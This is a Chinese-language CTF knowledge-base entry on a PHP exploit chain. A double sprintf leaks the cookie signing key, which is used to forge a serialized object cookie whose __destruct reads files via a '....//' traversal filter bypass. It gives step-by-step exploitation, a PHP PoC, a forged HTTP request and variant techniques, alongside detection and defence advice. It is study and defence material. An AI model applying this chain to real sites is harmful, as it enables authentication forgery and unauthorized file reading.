---
id: web-generic-auth-cookie-php-serialize-md5-sprintf-key-leak-destruct-file-read
title: PHP 序列化 Cookie 签名伪造链：POST nickname=%s 双重 sprintf 泄漏 eancrykey，以 md5(key.serialize) 伪造序列化登录 Cookie 触发 __destruct file_get_contents 读文件（....// 绕 ../ 过滤、长度 18 约束）
type: scenario
domain: web
path: web/generic/auth/cookie
technique: php-serialize-cookie-md5-sprintf-key-leak-destruct-file-read
tags:
- php
- cookie
- serialize
- unserialize
- md5
- sprintf
- format-string
- destruct
- file-read
- filter-bypass
- auth
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1331
  verified_at: '2026-12-16T20:53:00+08:00'
  notes: 已对照原文全文及图片核对：Cookie 值为 serialize(数据) 加 md5(eancrykey 加 serialize(数据))，经 sprintf 泄露 key.txt 中 8 位 key，__destruct file_get_contents 读文件链路，Session/Application 源码与原文一致（cookie 名与头名已脱敏，key 示例取自原文脚本）；无比赛名/来源；dedup 仅自身 exact，related 候选（已知明文伪造会话 cookie、序列化对象改 isAdmin 等）非同链；原文无受影响版本，未设 affected_versions。
url: /docs/web/generic/auth/cookie/web-generic-auth-cookie-php-serialize-md5-sprintf-key-leak-destruct-file-read/
draft: false
kb_aliases:
- PHP 序列化 Cookie 伪造
- sprintf 泄漏密钥
- 双重 sprintf 泄露 eancrykey
- md5(key.serialize) 签名伪造
- __destruct file_get_contents
- '....// 绕过 str_replace'
- 反序列化 POP 文件读取
---

## 一句话结论

登录态 Cookie（原文名略，下文以 `auth_id` 代指）的值是 `serialize($data) . md5($eancrykey . serialize($data))`（`$eancrykey` 为 8 位随机串，来自 `../config/key.txt`）；拿到合法 Cookie 后在 `session_read()` 里 POST `nickname=%s`，两轮 `sprintf("Welcome my friend %s", $nickname)` → `sprintf(..., $eancrykey)` 会把密钥格式化出来；用泄漏的 key 离线签名 `O:11:"Application":1:{s:4:"path";s:21:"....//config/flag.txt";}` 作为 `auth_id` 发送，`unserialize()` 产出的 `Application` 对象在脚本结束触发 `__destruct()`：`sanitizepath()` 把 `....//` 中的 `../` 替换掉后恰好剩 `../config/flag.txt`（18 字节，满足 `strlen($path) !== 18` 校验），随后 `file_get_contents()` 读文件并 `response()` 回显，得到 flag。

## 原理

- **认证在本例是弱门槛**：`index.php` 前端 `index.js` 的 `auth()` 向 `/app/Auth.php` 发 POST 并带自定义用户名请求头（原文为站点自定义头，下文以 `X-User` 代指，值为空）；服务端 `Application::auth()` 只判断 `$_SERVER['HTTP_X_USER'] == 'admin'`，把该头部改成 `admin` 即可拿到后续 `/app/fL2XID2i0Cdh.php`（`Application.php`/`Session.php` 源码可见）。
- **Cookie 格式与签名校验**（`Session.php::session_read()`）：`$hash = substr($session, -32); $session = substr($session, 0, -32); if ($hash !== md5($this->eancrykey.$session)) return FALSE; $session = unserialize($session);`。签名只覆盖 `key . serialized`，密钥读自 `../config/key.txt`（`get_key()`），Cookie 名（原文自定义名，以 `auth_id` 代指）；因此知道 key 就能对任意序列化串签名。
- **双重 sprintf 泄漏 key**：通过校验后（先用服务端 `session_create()` 下发的合法 Cookie 即可），`if (!empty($_POST["nickname"]))` 分支执行 `$data = "Welcome my friend %s"; foreach ([$_POST["nickname"], $this->eancrykey] as $v) $data = sprintf($data, $v);`——第一次把 `nickname=%s` 原样代回 `%s`，第二次把 `$eancrykey` 代进去，响应里出现 `Welcome my friend <eancrykey>`（8 位串，如原文的 `EzblrbNS`）。
- **POP 链读文件**：`Application::__destruct()`：`$path = $this->sanitizepath($this->path); if (strlen($path) !== 18) exit(); $this->response(file_get_contents($path), 'Congratulations');`。`sanitizepath()` 先 `trim` 再 `str_replace('../', '', $path)`、`str_replace('..\\', '', $path)`——非递归删除、只做一次，`....//config/flag.txt`（21 字节）里 `../` 被删后拼成 `../config/flag.txt`（18 字节），既绕过滤又正好过长度校验；而目标路径 `../config/flag.txt` 正是 flag 位置（原文据 18 长约束猜出）。
- **为什么能触发**：`unserialize($session)` 不受 `is_array()` 检查影响已实例化对象，`Application` 的 `__destruct` 在脚本结束时必被调用；`response()` 把 `Congratulations` 和 `data` 以 JSON 输出。故伪造 Cookie 即触发任意文件读取。

## 触发条件

- PHP 站点用 `serialize(...) . md5(key . serialize(...))` 形式的 Cookie 作为登录态，且校验 key 可被泄漏（本例：sprintf 格式化串）。
- 存在一个反序列化可达的 `__destruct`/`__wakeup` 类（本例 `Application::__destruct` → `file_get_contents($this->path)`）。
- 目标文件路径能被凑到满足长度约束（18），且 `str_replace('../','')` 可被双写绕过。
- 自定义用户名请求头（如 `X-User`）可被用户篡改（HTTP 头信任）。

## 利用步骤

1. 读 `/js/index.js` 发现 `auth()` 用自定义请求头（`X-User`）做身份判断；Burp 里把它改成 `admin` 重放 → 得到访问 `app/fL2XID2i0Cdh.php` 的权限和 `Application.php`/`Session.php` 源码。
2. 带 `X-User: admin` 访问 `app/Session.php`：无 Cookie 时走 `session_create()`，响应会种下合法登录 Cookie（`serialize($userdata).md5($eancrykey.serialize($userdata))`）。
3. 带该 Cookie 再 POST `nickname=%s` → 两轮 sprintf → 响应 `Welcome my friend <eancrykey>`，泄漏 8 位密钥。
4. 本地构造 `class Application { var $path = '....//config/flag.txt'; }`，计算 `serialize($a) . md5($key . serialize($a))`（`....//config/flag.txt` 21 字节，sanitize 后 `../config/flag.txt` 恰 18 字节）。
5. URL 编码后作为 `auth_id` 发送 `POST /app/Session.php`（带 `X-User: admin`），`unserialize` 触发 `__destruct` → `file_get_contents('../config/flag.txt')` → 响应 JSON 的 `data` 即 flag。

## PoC

```php
<?php
class Application {
    var $path = '....//config/flag.txt';   // sanitize: 删掉中间 "../" -> "../config/flag.txt"（18）
}
$a = new Application();
$key = 'EzblrbNS';                         // 第 3 步 POST nickname=%s 泄漏的 eancrykey
echo serialize($a) . md5($key . serialize($a));
?>
```

```http
POST /app/Session.php HTTP/1.1
Host: target
X-User: admin
Content-Type: application/x-www-form-urlencoded
Cookie: auth_id=O%3A11%3A%22Application%22%3A1%3A%7Bs%3A4%3A%22path%22%3Bs%3A21%3A%22....%2F%2Fconfig%2Fflag.txt%22%3B%7D<md5(key.serialize)>

```

```text
响应: {"errMsg":"Congratulations","data":"<flag>"}
```

注：PoC 按原文脚本与 Burp 请求整理（key 为原文的泄漏值示例，原文响应中的 flag 未抄录）；未在本机复跑。

## 变体与关联

- 同类 PHP 序列化 Cookie 伪造：[[web-generic-auth-cookie-php-serialized-signature-forge]]（泄露签名密钥后离线伪造 `md5(username+key)` 序列化 Cookie）、[[web-generic-auth-cookie-serialized-object-isadmin-forgery]]（无签名直接改对象布尔位）。
- 双序列化/格式化泄漏类：[[web-python-ssti-str-format-double-format-dict-leak-flask-secret]]（Python str.format 双重格式化泄 secret，同一思路的 Python 版）。
- 变体：`nickname=%s%s...`/`%2$s`（`sprintf` 位置参数）或 `%1$s` 也可泄漏；Cookie 的签名可换 `md5(key.$data)`、`hmac` 等，只要有 key 泄漏即可伪造；POP 链目标可换其它 `__destruct`（unlink/写文件/SSRF）或 `__wakeup`；`str_replace('../','')` 绕过滤可双写 `....//`、`..././`（若只删一次）、`..%2f`（须服务端二次解码）等。
- 边界：`extract` 无关；`eancrykey` 无法泄漏（无格式化串、无文件读）时只能重放合法 Cookie；`sanitizepath` 若循环替换或 `realpath` 校验则绕过失败；长度校验若不是 18 需重找目标路径；`unserialize` 前若做 `allowed_classes` 限制则 POP 失效。

## 检测与防御

- 检测：自定义用户名请求头（如 `X-User`）被改值；`POST nickname` 含 `%s`/`%1$s` 等格式化占位符；Cookie 含 `O:` 序列化对象、`....//` 等路径串；`file_get_contents('../` 之类的越界路径访问日志。
- 防御：Cookie 签名用 `hash_hmac` 且 key 不落可读文件；不要把用户输入作为 `sprintf` 的格式串（用参数化拼接/转义 `%`）；`unserialize()` 用 `allowed_classes` 白名单或改 JSON；文件路径做规范化（`realpath` 后比对基目录白名单）而不是 `str_replace`；认证不要信任可伪造的自定义请求头；`__destruct` 里不要做基于对象属性的文件操作。
